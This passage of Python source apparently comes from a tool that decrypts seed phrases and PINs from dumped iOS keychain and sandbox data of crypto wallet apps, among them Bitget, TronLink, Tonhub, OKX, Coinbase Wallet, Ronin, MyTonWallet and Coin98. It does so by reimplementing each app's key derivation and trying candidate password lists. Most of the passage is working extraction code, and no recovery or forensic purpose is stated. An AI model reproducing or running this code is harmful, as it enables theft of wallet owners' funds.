    layouts.append(("tail12", tail_n, tail_body, None))
    if len(tail_body) > 16:
        layouts.append(("tail12_tag16", tail_n, tail_body[:-16], tail_body[-16:]))
    head_n, head_body = blob[:12], blob[12:]
    layouts.append(("head12", head_n, head_body, None))
    if len(head_body) > 16:
        layouts.append(("head12_tag16", head_n, head_body[16:], head_body[:16]))

    for _name, nonce, ct, tag in layouts:
        if not ct:
            continue
        for k in (key[:16], key[:32]):
            try:
                if tag is None:
                    pt = AES.new(k, AES.MODE_GCM, nonce=nonce).decrypt(ct)
                else:
                    pt = AES.new(k, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(ct, tag)
            except Exception:
                continue
            text = pt.decode("utf-8", errors="replace")
            if _looks_like_mnemonic(text):
                return text.strip()
    return None


def _bitget_outer_inner(token_hex, kauth_hex):
    outer = binascii.unhexlify(token_hex)
    pt = AES.new(binascii.unhexlify(kauth_hex), AES.MODE_ECB).decrypt(outer)
    if not pt.startswith(b"bkMagic^^^"):
        return None
    tail = pt[len(b"bkMagic^^^") :]
    pad = tail[-1] if tail else 0
    if 1 <= pad <= 16 and tail[-pad:] == bytes([pad]) * pad:
        tail = tail[:-pad]
    m = re.search(rb"[A-Za-z0-9+/=]+", tail)
    if not m:
        return None
    b64 = m.group().decode()
    b64 += "=" * ((4 - len(b64) % 4) % 4)
    try:
        return base64.b64decode(b64)
    except Exception:
        return None


def _bitget_identity_tokens_from_db(sandbox_bitget):
    db_b64 = sandbox_bitget.get("Documents/bitkeep.db")
    if not db_b64:
        return []
    import sqlite3
    import os
    import tempfile

    raw = base64.b64decode(db_b64)
    fd, path = tempfile.mkstemp(suffix=".db")
    try:
        os.write(fd, raw)
        os.close(fd)
        con = sqlite3.connect(path)
        rows = con.execute("SELECT id, name, token FROM my_identities").fetchall()
        con.close()
    finally:
        os.unlink(path)
    return [{"id": r[0], "name": r[1], "token_hex": r[2]} for r in rows]


def _bitget_stored_pin(data):
    """PIN saved in keychain: kPinPasswordNew opened by aesKeyName (AES-256-ECB of MD5 hex)."""
    from Crypto.Util.Padding import unpad

    items = {}
    for item in data["keychain"]["wallets"].get("bitget", {}).get("items", []):
        items[item.get("account")] = kc_utf8(item)
    aes_name = items.get("aesKeyName") or ""
    pin_b64 = items.get("kPinPasswordNew") or ""
    if not aes_name or not pin_b64:
        return None
    try:
        key = hashlib.md5(aes_name.encode()).hexdigest().encode("utf-8")
        pt = unpad(AES.new(key, AES.MODE_ECB).decrypt(base64.b64decode(pin_b64)), 16)
        text = pt.decode("utf-8").strip()
    except Exception:
        return None
    if text.isdigit():
        return text
    return None


def _bitget_password_key(password, token_key):
    return hashlib.md5((password + BITGET_PEPPER + (token_key or "")).encode()).hexdigest()


def _bitget_inner_mnemonic(blob, mnemonic_uuid):
    from Crypto.Util.Padding import unpad

    if not blob or not mnemonic_uuid:
        return None
    key = hashlib.md5(mnemonic_uuid.encode()).hexdigest().encode("utf-8")
    try:
        pt = unpad(AES.new(key, AES.MODE_ECB).decrypt(blob), 16)
        text = pt.decode("utf-8").strip()
    except Exception:
        return None
    return text if _looks_like_mnemonic(text) else None


def _bitget_merge_key_material(*parts):
    return "".join(p for p in parts if p is not None)


def _bitget_generate_sha256_style_keys(pwd, token_key, wallet_id, extra_mids=()):
    """Approximate secure_white _generateSha256Key: pool516 + pool22 + pwd, merged with extra salts."""
    pool22 = ("", BITGET_PEPPER, token_key, "|^^bkMagic^^|", "desMAC", "bkMagic^^^")
    mids = (
        "",
        token_key,
        BITGET_PEPPER,
        wallet_id,
        "PKCS7",
        "AES/",
        "key",
        "maxKeyLength",
        "kTokenKey",
        "Empty Current Identity",
    )
    mids = mids + tuple(extra_mids)
    out = []
    seen = set()

    def add_key(material):
        k = _bitget_sha128_key(material)
        if k not in seen:
            seen.add(k)
            out.append(k)

    for s22 in pool22:
        concat = _bitget_merge_key_material(BITGET_POOL516_SALT, s22, pwd)
        for mid565 in mids:
            for mid7666 in mids:
                # merge(mid565, concat, mid7666) then SHA256(merged + concat) — AOT @ ~0xdcde14 / 0xdcde20
                merged = _bitget_merge_key_material(mid565, concat, mid7666)
                add_key(_bitget_merge_key_material(merged, concat))
                add_key(_bitget_merge_key_material(concat, merged))
        for mid in mids:
            for material in (
                concat,
                _bitget_merge_key_material(concat, mid),
                _bitget_merge_key_material(mid, concat),
                _bitget_merge_key_material(concat, mid, token_key, BITGET_PEPPER),
                _bitget_merge_key_material(token_key, BITGET_PEPPER, pwd, BITGET_POOL516_SALT, s22, mid),
            ):
                add_key(material)
    return out


def _bitget_inner_key_candidates(pwd, token_key, wallet_id, aes_key, pin_blob, sand_blob, extra_mids=()):
    keys = _bitget_generate_sha256_style_keys(pwd, token_key, wallet_id, extra_mids)
    seen = set(keys)
    for material in (
        token_key + BITGET_PEPPER + pwd,
        BITGET_PEPPER + token_key + pwd,
        pwd + token_key + BITGET_PEPPER,
        wallet_id + pwd + BITGET_PEPPER,
        wallet_id + pwd + token_key,
    ):
        k = _bitget_sha128_key(material)
        if k not in seen:
            seen.add(k)
            keys.append(k)
    if aes_key and len(aes_key) >= 16:
        keys.append(aes_key[:16])
        if pwd:
            keys.append(_bitget_sha128_key(aes_key, pwd))
            keys.append(hashlib.sha256(aes_key + pwd.encode()).digest()[:16])
    if pin_blob and len(pin_blob) >= 16:
        keys.append(pin_blob[:16])
    if sand_blob and len(sand_blob) >= 16:
        for off in (0, 16, 32, 48):
            if off + 16 <= len(sand_blob):
                keys.append(sand_blob[off : off + 16])
    return keys


def process_bitget(data, results, derived_passwords, extra_passwords=None):
    kc_map = {}
    for item in data["keychain"]["wallets"].get("bitget", {}).get("items", []):
        acc = item.get("account") or item.get("service") or "?"
        s = kc_utf8(item)
        if s is not None:
            kc_map[acc] = s
        else:
            kc_map[acc] = kc_raw(item)

    out = {
        "keychain_items": len(data["keychain"]["wallets"].get("bitget", {}).get("items", [])),
        "keychain_accounts": list(kc_map.keys()),
    }

    sandbox = (data.get("sandbox") or {}).get("bitget") or {}
    plist = {}
    pref_b64 = sandbox.get("Library/Preferences/com.bitkeep.os.plist")
    if pref_b64:
        try:
            plist = plistlib.loads(base64.b64decode(pref_b64))
            out["kTokenKey"] = plist.get("flutter.kTokenKey")
            out["kAuth"] = plist.get("flutter.kAuth")
            out["pin_password_normal_text"] = plist.get("flutter.pin_password_normal_text")
            out["mnemonic_key_uuid_in_sandbox"] = plist.get("flutter.mnemonic_key_uuid_in_sandbox")
        except Exception as e:
            out["sandbox_plist_error"] = str(e)
    else:
        out["sandbox_note"] = "no bitget sandbox plist (merge sb_bitget.bin)"

    kauth = out.get("kAuth")
    if pref_b64 and not kauth:
        out["kAuth_missing"] = True

    passwords = derived_passwords
    if extra_passwords:
        passwords = merge_extra_passwords(passwords, extra_passwords, "bitget_cli")
    pwd_list = [d["password"] for d in passwords]

    extra_mids = []
    if plist.get("flutter.kMyIMEI"):
        extra_mids.append(plist["flutter.kMyIMEI"])
    if plist.get("flutter.fingerprintVerificationTokenKey"):
        extra_mids.append(plist["flutter.fingerprintVerificationTokenKey"][:32])
    for kc_name in ("mnemonic_key_uuid", "pin_code_key_uuid"):
        v = kc_map.get(kc_name)
        if isinstance(v, (bytes, bytearray)):
            try:
                extra_mids.append(v.decode("utf-8"))
            except Exception:
                pass
        elif isinstance(v, str):
            extra_mids.append(v)

    aes_key = pin_blob = sand_blob = None
    try:
        if kc_map.get("aesKeyName"):
            aes_key = base64.b64decode(kc_map["aesKeyName"])
        if kc_map.get("kPinPasswordNew"):
            pin_blob = base64.b64decode(kc_map["kPinPasswordNew"])
    except Exception as e:
        out["keychain_decode_error"] = str(e)

    if out.get("mnemonic_key_uuid_in_sandbox"):
        try:
            sand_blob = base64.b64decode(out["mnemonic_key_uuid_in_sandbox"])
        except Exception:
            sand_blob = None

    token_key = out.get("kTokenKey") or ""
    identities = _bitget_identity_tokens_from_db(sandbox) if sandbox else []
    out["identities"] = [{"id": i["id"], "name": i["name"], "inner_len": None} for i in identities]

    mnemonic_uuid = kc_map.get("mnemonic_key_uuid")
    if isinstance(mnemonic_uuid, (bytes, bytearray)):
        mnemonic_uuid = mnemonic_uuid.decode("utf-8", errors="ignore")
    mnemonic_uuid = (mnemonic_uuid or "").strip()

    mnemonics = []
    if token_key and mnemonic_uuid and identities:
        for pwd in pwd_list:
            found = []
            for ident in identities:
                inner = _bitget_outer_inner(ident["token_hex"], _bitget_password_key(pwd, token_key))
                if inner is None:
                    continue
                for row in out["identities"]:
                    if row["id"] == ident["id"]:
                        row["inner_len"] = len(inner)
                phrase = _bitget_inner_mnemonic(inner, mnemonic_uuid)
                if phrase:
                    found.append({"mnemonic": phrase})
            if found:
                mnemonics = found
                break

    if mnemonics:
        out.update({"status": "success", "method": "md5_ecb_outer_then_uuid_md5_aes256_ecb", "mnemonics": mnemonics})
        results["bitget"] = out
        return

    pin_blob_b64 = kc_map.get("kPinPasswordNew")
    if pin_blob_b64 and pwd_list and aes_key:
        pin_blob = base64.b64decode(pin_blob_b64)
        for pwd in pwd_list:
            for key in (aes_key, hashlib.sha256(pwd.encode()).digest(), hashlib.sha256(aes_key).digest()):
                if len(key) not in (16, 24, 32):
                    continue
                try:
                    pt = AES.new(key[:32], AES.MODE_ECB).decrypt(pin_blob.ljust(16, b"\0")[:16])
                    text = pt.decode("utf-8", errors="ignore")
                    if text.isdigit() and 4 <= len(text) <= 8:
                        out["pin_ecb_candidate"] = text
                except Exception:
                    pass

    out.update({
        "status": "failed",
        "method": "kAuth_ecb_outer_ok_inner_gcm",
        "reason": "outer bkMagic OK; inner ~95B AES-GCM: pool #7665/#7666 unresolved in snapshot (Blutter cid 47/20604); decryptToken order token+pepper+pwd tried",
    })
    if identities and kauth:
        out["outer_decrypted"] = True
    results["bitget"] = out


def _tronlink_sandbox_maps(data):
    sandbox = data.get("sandbox") or {}
    maps = []
    for key, files in sandbox.items():
        if not isinstance(files, dict) or not files:
            continue
        if "tronlink" in str(key).lower():
            maps.append(files)
    return maps


def _looks_like_mnemonic(text):
    words = str(text or "").strip().split()
    return 12 <= len(words) <= 24 and all(re.fullmatch(r"[a-zA-Z]+", w) for w in words)


def _keystore_from_blob(blob):
    if blob is None:
        return None
    if isinstance(blob, dict):
        return blob if blob.get("crypto") else None
    if isinstance(blob, (bytes, bytearray)):
        try:
            blob = blob.decode("utf-8")
        except Exception:
            return None
    text = str(blob).strip()
    if not text or text in ("None", "null"):
        return None
    if text[:1] in "{[":
        try:
            obj = json.loads(text)
        except json.JSONDecodeError:
            return None
        if isinstance(obj, dict) and obj.get("crypto"):
            return obj
    return None


def _tronlink_passwords(extra_passwords):
    ordered = [""]
    for pwd in list(TRONLINK_KNOWN_PASSWORDS) + list(extra_passwords or []):
        if pwd not in ordered:
            ordered.append(pwd)
    return ordered


def _wallet_rows_from_tronlink_sqlite(raw_sqlite):
    import os
    import sqlite3
    import tempfile

    fd, path = tempfile.mkstemp(suffix=".sqlite")
    try:
        os.write(fd, raw_sqlite)
        os.close(fd)
        fd = None
        conn = sqlite3.connect(path)
        try:
            cur = conn.cursor()
            cur.execute("SELECT name FROM sqlite_master WHERE type='table' AND name='Wallet'")
            if not cur.fetchone():
                return []
            cur.execute("PRAGMA table_info(Wallet)")
            cols = [c[1] for c in cur.fetchall()]
            cur.execute("SELECT * FROM Wallet")
            return [dict(zip(cols, row)) for row in cur.fetchall()]
        finally:
            conn.close()
    finally:
        if fd is not None:
            os.close(fd)
        try:
            os.unlink(path)
        except OSError:
            pass


def _mnemonic_from_tronlink_plaintext(pt):
    if isinstance(pt, str):
        pt = pt.encode("utf-8")
    raw = pt.split(b"\x00", 1)[0]
    text = raw.decode("utf-8", errors="replace").strip()
    if _looks_like_mnemonic(text):
        return text
    return None


def _decrypt_tronlink_secret(blob, passwords):
    """Return (mnemonic, password_used, method) or (None, None, None)."""
    if _looks_like_mnemonic(blob):
        return str(blob).strip(), "", "plaintext"
    ks = _keystore_from_blob(blob)
    if not ks:
        return None, None, None
    crypto = ks.get("crypto") or ks.get("Crypto")
    if not crypto:
        return None, None, None
    for pwd in passwords:
        try:
            pt = decrypt_eth_keystore(crypto, pwd)
        except Exception:
            pt = None
        if not pt:
            continue
        mnemonic = _mnemonic_from_tronlink_plaintext(pt)
        if mnemonic:
            return mnemonic, pwd, "keystore_utc"
    return None, None, None


def process_tronlink(data, results, extra_passwords=None):
    passwords = _tronlink_passwords(extra_passwords)
    secret_fields = ("mnemonic", "mnemonicKeyStore", "keystore", "privateKeyStore", "privateKey")
    found = []
    wallet_rows = 0
    saw_sqlite = False

    for files in _tronlink_sandbox_maps(data):
        for path, b64 in files.items():
            if "keystore/UTC--" not in str(path):
                continue
            try:
                raw = base64.b64decode(b64)
                ks = json.loads(raw)
            except Exception:
                continue
            mnemonic, used, method = _decrypt_tronlink_secret(ks, passwords)
            if not mnemonic:
                continue
            found.append(
                {
                    "mnemonic": mnemonic,
                    "address": ks.get("address") or "",
                    "field": "keystore",
                    "method": method,
                    "password": used,
                    "file": path,
                }
            )
        if found:
            break
        for path, b64 in files.items():
            if not str(path).endswith("TronLinkData.sqlite"):
                continue
            saw_sqlite = True
            try:
                raw = base64.b64decode(b64)
            except Exception:
                continue
            rows = _wallet_rows_from_tronlink_sqlite(raw)
            wallet_rows += len(rows)
            for row in rows:
                for field in secret_fields:
                    mnemonic, used, method = _decrypt_tronlink_secret(row.get(field), passwords)
                    if not mnemonic or not _looks_like_mnemonic(mnemonic):
                        continue
                    found.append(
                        {
                            "mnemonic": mnemonic,
                            "address": row.get("address") or "",
                            "field": field,
                            "method": method,
                            "password": used,
                            "file": path,
                        }
                    )
                    break

    if found:
        results["tronlink"] = {
            "status": "success",
            "method": found[0]["method"],
            "mnemonics": [{"mnemonic": item["mnemonic"]} for item in found],
            "wallets": found,
        }
        return

    import sys

    reason = (
        "TronLinkData.sqlite 里没有可解的助记词"
        if saw_sqlite
        else "没有 TronLink 沙盒 sqlite"
    )
    print(f"[decrypt_war] tronlink: {reason}", file=sys.stderr)
    results["tronlink"] = {
        "status": "failed",
        "method": "sandbox_sqlite",
        "reason": reason,
        "wallet_rows": wallet_rows,
        "tried_without_password": True,
        "tried_passwords": [p for p in passwords if p],
    }


TONHUB_MMKV = "com.tonhub.app/Documents/mmkv/mmkv.default"


def _tonhub_open_box(key, blob):
    return SecretBox(key).decrypt(blob[24:], blob[:24])


def _tonhub_passcode_key(password, salt_hex):
    # @ton/crypto pbkdf2_sha512 treats the stored salt as a UTF-8 hex string.
    return PBKDF2(password.encode("utf-8"), salt_hex.encode("utf-8"), 32, count=100000, hmac_hash_module=SHA512)


def _tonhub_mnemonics_from_mmkv(mmkv, passwords):
    text = mmkv.decode("latin-1", errors="replace")
    salt_m = re.search(r"ton-storage-passcode-naclA@([0-9a-fA-F]{64})", text)
    enc_m = re.search(r"ton-storage-passcode-enc-key-[0-9a-fA-F]{64}a`([A-Za-z0-9+/=]+)", text)
    state_m = re.search(r'\{"version":2,"selected":0,"addresses":\[.*?\]\}', text)
    if not (salt_m and enc_m and state_m):
        return []
    state = json.loads(state_m.group())
    enc_key_blob = base64.b64decode(enc_m.group(1))
    phrases = []
    for pwd in passwords:
        try:
            app_key = _tonhub_open_box(_tonhub_passcode_key(pwd, salt_m.group(1)), enc_key_blob)
        except Exception:
            continue
        for item in state.get("addresses") or []:
            secret = item.get("secretKeyEnc")
            if not secret:
                continue
            try:
                pt = _tonhub_open_box(app_key, base64.b64decode(secret))
            except Exception:
                continue
            phrase = " ".join(pt.decode("utf-8", errors="replace").split())
            if _looks_like_mnemonic(phrase):
                phrases.append(phrase)
        if phrases:
            break
    return phrases


def _load_tonhub_mmkv():
    import os
    import tarfile

    candidates = []
    folder = os.path.dirname(os.path.abspath(__file__))
    for name in ("sb_tonhub.json", "sb_tonhub.bin"):
        candidates.append(os.path.join(folder, name))
    candidates.append("/Users/qq/Downloads/sb_tonhub.json")
    for path in candidates:
        if not os.path.isfile(path):
            continue
        if path.endswith(".json"):
            body = json.load(open(path)).get("body") or {}
            raw = base64.b64decode(body.get("data") or "")
            tf = tarfile.open(fileobj=__import__("io").BytesIO(raw))
        else:
            tf = tarfile.open(path)
        try:
            return path, tf.extractfile(TONHUB_MMKV).read()
        except Exception:
            continue
        finally:
            tf.close()
    return None, None


def process_tonhub(data, results, extra_passwords=None):
    passwords = list(TONHUB_KNOWN_PASSWORDS)
    for pwd in extra_passwords or []:
        if pwd not in passwords:
            passwords.append(pwd)

    source, mmkv = None, None
    embedded = _sandbox_file_bytes(data, "tonhub")
    if embedded:
        mmkv = next(iter(embedded.values()))
        source = "sandbox.tonhub"
    if mmkv is None:
        source, mmkv = _load_tonhub_mmkv()
    if mmkv is None:
        results["tonhub"] = {"status": "skipped", "reason": "no sandbox data"}
        return

    phrases = _tonhub_mnemonics_from_mmkv(mmkv, passwords)
    if phrases:
        results["tonhub"] = {
            "status": "success",
            "method": "pbkdf2_sha512_secretbox",
            "source": source,
            "password": next((x for x in passwords if x), ""),
            "mnemonics": [{"mnemonic": p} for p in phrases],
        }
        return

    results["tonhub"] = {
        "status": "failed",
        "method": "pbkdf2_sha512_secretbox",
        "source": source,
        "reason": "mmkv.default present; password did not open secretKeyEnc",
    }


OKX_WALLET_DBS = (
    "com.okx.wallet/Documents/wallet",
    "com.okex.OKExAppstoreFull/Documents/wallet",
)


def _okx_aes_key(password, pwd_hash_hex):
    aes = bytearray(binascii.unhexlify(pwd_hash_hex))
    hb = keccak.new(digest_bits=256)
    hb.update(password.encode("utf-8"))
    digest = hb.digest()
    aes[:8] = digest[:8]
    aes[-8:] = digest[-8:]
    return bytes(aes)


def _okx_decrypt_data_field(data_b64, password, pwd_hashes):
    from Crypto.Util.Padding import unpad

    blob = base64.b64decode(data_b64)
    for pwd_hash in pwd_hashes:
        key = _okx_aes_key(password, pwd_hash)
        try:
            pt = unpad(AES.new(key, AES.MODE_CBC, key[:16]).decrypt(blob), 16)
        except Exception:
            continue
        for raw in (pt, pt[16:] if len(pt) > 16 else b""):
            text = raw.decode("utf-8", errors="replace").strip().rstrip("\x00")
            if _looks_like_mnemonic(text):
                return text
    return None


def _sandbox_file_bytes(data, bucket):
    files = (data.get("sandbox") or {}).get(bucket) or {}
    out = {}
    for path, blob in files.items():
        if not isinstance(blob, str) or not blob:
            continue
        try:
            out[path] = base64.b64decode(blob)
        except Exception:
            continue
    return out


def _okx_mnemonics_from_sqlite(raw, passwords):
    import os
    import sqlite3
    import tempfile

    fd, db_path = tempfile.mkstemp(suffix=".db")
    try:
        os.write(fd, raw)
        os.close(fd)
        con = sqlite3.connect(db_path)
        rows = con.execute("SELECT data FROM wallet").fetchall()
        time_row = con.execute("SELECT _value FROM keyValues WHERE _key='time'").fetchone()
        con.close()
    finally:
        os.unlink(db_path)
    if not time_row:
        return []
    hashes = json.loads(time_row[0])
    if isinstance(hashes, str):
        hashes = json.loads(hashes)
    phrases = []
    for (data_b64,) in rows:
        for pwd in passwords:
            phrase = _okx_decrypt_data_field(data_b64, pwd, hashes)
            if phrase:
                phrases.append(phrase)
                break
    return phrases


def _okx_mnemonics_from_tar(path, passwords):
    import tarfile

    phrases = []
    with tarfile.open(path, "r") as tf:
        for member in OKX_WALLET_DBS:
            try:
                raw = tf.extractfile(member).read()
            except Exception:
                continue
            for phrase in _okx_mnemonics_from_sqlite(raw, passwords):
                if phrase not in phrases:
                    phrases.append(phrase)
    return phrases


def _find_sandbox_bin(prefix):
    import os

    folder = os.path.dirname(os.path.abspath(__file__))
    try:
        names = sorted(os.listdir(folder))
    except OSError:
        return None
    prefix = prefix.lower()
    for name in names:
        lower = name.lower()
        if lower.startswith(prefix) and lower.endswith(".bin"):
            return os.path.join(folder, name)
    return None


def process_okx(data, results, derived_passwords=None, extra_passwords=None):
    items = items_for_wallet(data, "okx")
    passwords = list(OKX_KNOWN_PASSWORDS)
    for pwd in list(extra_passwords or []) + [d["password"] for d in derived_passwords or []]:
        if pwd not in passwords:
            passwords.append(pwd)
    phrases = []
    source = None
    for path, raw in _sandbox_file_bytes(data, "okx").items():
        if not str(path).endswith("Documents/wallet"):
            continue
        for phrase in _okx_mnemonics_from_sqlite(raw, passwords):
            if phrase not in phrases:
                phrases.append(phrase)
        source = "sandbox.okx"
    if not phrases:
        tar_path = _find_sandbox_bin("sb_okx")
        phrases = _okx_mnemonics_from_tar(tar_path, passwords) if tar_path else []
        source = tar_path
    if phrases:
        results["okx"] = {
            "status": "success",
            "method": "wallet_sqlite_aes_cbc",
            "source": source,
            "mnemonics": [{"mnemonic": p} for p in phrases],
        }
        return
    out = {
        "keychain_items": len(items),
        "bundle_ids": ["com.okex.OKExAppstoreFull", "com.okx.wallet"],
        "status": "failed",
        "method": "wallet_sqlite_aes_cbc",
        "reason": "no mnemonic from sb_okx.bin Documents/wallet",
    }
    results["okx"] = out


COINBASE_PLIST = "org.toshi.distribution/Library/Preferences/org.toshi.distribution.plist"
COINBASE_SALT_KEY = "userDefaults_localSignerPinSalt_Data.Type"


def _coinbase_pin_salt(data=None):
    import tarfile

    raw = None
    if data is not None:
        for path, blob in _sandbox_file_bytes(data, "coinbase").items():
            if str(path).endswith(COINBASE_PLIST) or str(path).endswith("org.toshi.distribution.plist"):
                raw = blob
                break
    if raw is None:
        tar_path = _find_sandbox_bin("sb_coinbase")
        if not tar_path:
            return None
        with tarfile.open(tar_path, "r:") as tf:
            raw = tf.extractfile(COINBASE_PLIST).read()
    salt = plistlib.loads(raw).get(COINBASE_SALT_KEY)
    if isinstance(salt, (bytes, bytearray)) and len(salt) == 32:
        return bytes(salt)
    return None


def _coinbase_phrases(blob, salt, passwords):
    from Crypto.Util.Padding import unpad

    phrases = []
    for pwd in passwords:
        try:
            key = PBKDF2(pwd.encode("utf-8"), salt, 32, count=50000, hmac_hash_module=SHA256)
            pt = unpad(AES.new(key, AES.MODE_CBC, blob[:16]).decrypt(blob[16:]), 16)
            obj = json.loads(pt.decode("utf-8"))
        except Exception:
            continue
        values = obj.values() if isinstance(obj, dict) else []
        for val in values:
            if isinstance(val, str) and _looks_like_mnemonic(val) and val not in phrases:
                phrases.append(val)
        if phrases:
            break
    return phrases


def process_coinbase_wallet(data, results, derived_passwords, extra_passwords=None):
    items = items_for_wallet(data, "coinbase_wallet")
    passwords = list(COINBASE_KNOWN_PASSWORDS)
    for pwd in list(extra_passwords or []) + [d["password"] for d in derived_passwords]:
        if pwd not in passwords:
            passwords.append(pwd)
    blob = None
    for item in items:
        if item.get("account") == "coinbase-wallet" and "Mnemonic" in (item.get("service") or ""):
            blob = kc_raw(item)
            break
    salt = _coinbase_pin_salt(data)
    phrases = _coinbase_phrases(blob, salt, passwords) if blob and salt else []
    if phrases:
        results["coinbase_wallet"] = {
            "status": "success",
            "method": "pbkdf2_sha256_aes_cbc",
            "mnemonics": [{"mnemonic": p} for p in phrases],
        }
        return
    results["coinbase_wallet"] = {
        "keychain_items": len(items),
        "status": "partial",
        "method": "pbkdf2_sha256_aes_cbc",
        "reason": "PIN mnemonic present; password did not open it",
    }


def _ronin_cryptojs_decrypt(blob, password):
    """PBKDF2-SHA512(password, salt as the base64 string, 5000) + AES-256-CBC."""
    from Crypto.Util.Padding import unpad

    ct = base64.b64decode(blob["cipher"])
    iv = binascii.unhexlify(blob["iv"])
    key = PBKDF2(password.encode("utf-8"), blob["salt"].encode("utf-8"), 32, count=5000, hmac_hash_module=SHA512)
    pt = unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ct), 16)
    return pt.decode("utf-8")


def process_ronin_wallet(data, results, derived_passwords, extra_passwords=None):
    items = items_for_wallet(data, "ronin_wallet")
    passwords = list(RONIN_KNOWN_PASSWORDS)
    for pwd in list(extra_passwords or []) + [d["password"] for d in derived_passwords]:
        if pwd not in passwords:
            passwords.append(pwd)

    wallet_pw = None
    seed_blobs = []
    for item in items:
        acc = item.get("account") or ""
        j = kc_json(item)
        if not j:
            continue
        if acc == "wallet-password" and j.get("WALLET_PASSWORD"):
            wallet_pw = json.loads(j["WALLET_PASSWORD"])
        if acc == "wallet-account":
            for key, val in j.items():
                if key.startswith("SEED_PHRASE|"):
                    seed_blobs.append((key, json.loads(val)))

    phrases = []
    if wallet_pw and seed_blobs:
        for pwd in passwords:
            try:
                inner_pw = _ronin_cryptojs_decrypt(wallet_pw, pwd)
            except Exception:
                continue
            for _name, blob in seed_blobs:
                try:
                    plain = _ronin_cryptojs_decrypt(blob, inner_pw)
                except Exception:
                    continue
                try:
                    seed = json.loads(plain).get("seed")
                except json.JSONDecodeError:
                    seed = plain
                if seed and _looks_like_mnemonic(seed) and seed not in phrases:
                    phrases.append(seed)
            if phrases:
                break

    if phrases:
        results["ronin_wallet"] = {
            "status": "success",
            "method": "pbkdf2_sha512_aes256_cbc",
            "mnemonics": [{"mnemonic": p} for p in phrases],
        }
        return

    results["ronin_wallet"] = {
        "status": "failed",
        "method": "pbkdf2_sha512_aes256_cbc",
        "reason": "wallet-password/SEED_PHRASE present; password did not open them",
        "keychain_items": len(items),
    }


def _mtw_gcm_open(key, blob):
    nonce, ct, tag = blob[:12], blob[12:-16], blob[-16:]
    return AES.new(key, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(ct, tag)


def _mtw_mnemonics(items, passwords):
    hw = cred = None
    secrets = []
    for item in items:
        acc = item.get("account") or ""
        if acc == "mtw_enclave_data":
            hw = kc_raw(item)
        elif acc == "auth:passcode_credential":
            cred = kc_json(item)
        elif acc.startswith("secret#"):
            text = kc_utf8(item)
            if text:
                secrets.append(text.replace("\\/", "/"))
    if not hw or not cred or not secrets:
        return []
    salt = base64.b64decode(cred["salt"])
    wrapped = base64.b64decode(cred["wrappedMasterKey"].replace("\\/", "/"))
    kek_enc = _mtw_gcm_open(hw, wrapped).decode("utf-8")
    phrases = []
    for pwd in passwords:
        try:
            kek = PBKDF2(pwd.encode("utf-8"), salt, 32, count=100000, hmac_hash_module=SHA256)
            master = _mtw_gcm_open(kek, base64.b64decode(kek_enc))
        except Exception:
            continue
        for secret in secrets:
            try:
                inner = _mtw_gcm_open(hw, base64.b64decode(secret)).decode("utf-8")
                phrase = " ".join(_mtw_gcm_open(master, base64.b64decode(inner)).decode("utf-8").split())
            except Exception:
                continue
            if _looks_like_mnemonic(phrase) and phrase not in phrases:
                phrases.append(phrase)
        if phrases:
            break
    return phrases


def process_mytonwallet(data, results, derived_passwords, extra_passwords=None):
    items = items_for_wallet(data, "mytonwallet")
    out = {
        "keychain_items": len(items),
        "bundle_id": "org.mytonwallet.app",
        "status": "partial",
        "method": "keychain_extract",
    }
    for item in items:
        acc = item.get("account") or ""
        svc = item.get("service") or ""
        if acc == "auth:passcode_credential":
            j = kc_json(item)
            if j:
                out["passcode_credential"] = j
        if acc == "secret#0-mainnet":
            out["encrypted_secret_b64"] = kc_utf8(item)
        if acc == "6163636f756e7473":  # hex for "accounts"
            j = kc_json(item)
            if j:
                out["accounts_metadata"] = j
        elif acc == "accounts" or (svc == "cap_sec" and "account" in acc.lower()):
            j = kc_json(item)
            if j:
                out["accounts_metadata"] = j
        # cap_sec stores hex-encoded account names
        raw_acc = item.get("account") or ""
        try:
            decoded_acc = binascii.unhexlify(raw_acc).decode()
        except Exception:
            decoded_acc = raw_acc
        if decoded_acc == "accounts":
            j = kc_json(item)
            if j:
                out["accounts_metadata"] = j

    if out.get("accounts_metadata"):
        accounts = []
        for acct_id, info in out["accounts_metadata"].items():
            if not isinstance(info, dict):
                continue
            by_chain = info.get("byChain", {})
            for chain, chain_info in by_chain.items():
                accounts.append({
                    "account_id": acct_id,
                    "chain": chain,
                    "address": chain_info.get("address"),
                    "publicKey": chain_info.get("publicKey"),
                    "version": chain_info.get("version"),
                })
        if accounts:
            out["extracted_accounts"] = accounts

    passwords = list(MYTONWALLET_KNOWN_PASSWORDS)
    for pwd in list(extra_passwords or []) + [d["password"] for d in derived_passwords]:
        if pwd not in passwords:
            passwords.append(pwd)
    phrases = _mtw_mnemonics(items, passwords)
    if phrases:
        results["mytonwallet"] = {
            "status": "success",
            "method": "pbkdf2_sha256_aes_gcm_enclave",
            "mnemonics": [{"mnemonic": p} for p in phrases],
        }
        return

    out["reason"] = "enclave secret present; password did not open it"
    results["mytonwallet"] = out


def process_coin98_sandbox(data, results, derived_passwords):
    """Try decrypting coin98 sandbox CryptoJS mnemonics with export-derived passwords."""
    if "coin98" not in results:
        return
    sandbox = data.get("sandbox", {}).get("coin98", {})
    if not sandbox:
        return
    passwords = list(dict.fromkeys(d["password"] for d in derived_passwords))
    attempts = []
    for path, b64 in sandbox.items():
        if not path.endswith(".json") and "manifest" in path:
            continue
        try:
            arr = json.loads(base64.b64decode(b64))
        except Exception:
            continue
        if not isinstance(arr, list):
            continue
        for w in arr:
            enc = w.get("mnemonic", "")
            if not enc.startswith("U2F"):
                continue
            for pwd in passwords:
                plain = cryptojs_aes_decrypt_encrypted_b64(enc, pwd)
                attempts.append({"file": path, "password_source": pwd, "ok": bool(plain)})
                if plain and re.match(r"^[a-z]+( [a-z]+){11,23}$", plain):
                    results["coin98"].setdefault("sandbox_decrypted", []).append({
                        "file": path,
                        "name": w.get("name"),
                        "address": w.get("address"),
                        "password_source": pwd,
                        "mnemonic": plain,
                    })
    if attempts and not results["coin98"].get("sandbox_decrypted"):
        results["coin98"]["sandbox_cryptojs_attempts"] = len(attempts)
        results["coin98"]["sandbox_note"] = "keychain plaintext already extracted; sandbox CryptoJS layer not unlocked by derived passwords"


def cryptojs_aes_decrypt_encrypted_b64(b64_str, password):
    try:
        raw = base64.b64decode(b64_str)
        if raw[:8] != b"Salted__":
            return None
        salt = raw[8:16]
        ct = raw[16:]
        derived = b""
        prev = b""
        while len(derived) < 48:
            prev = hashlib.md5(prev + password.encode() + salt).digest()
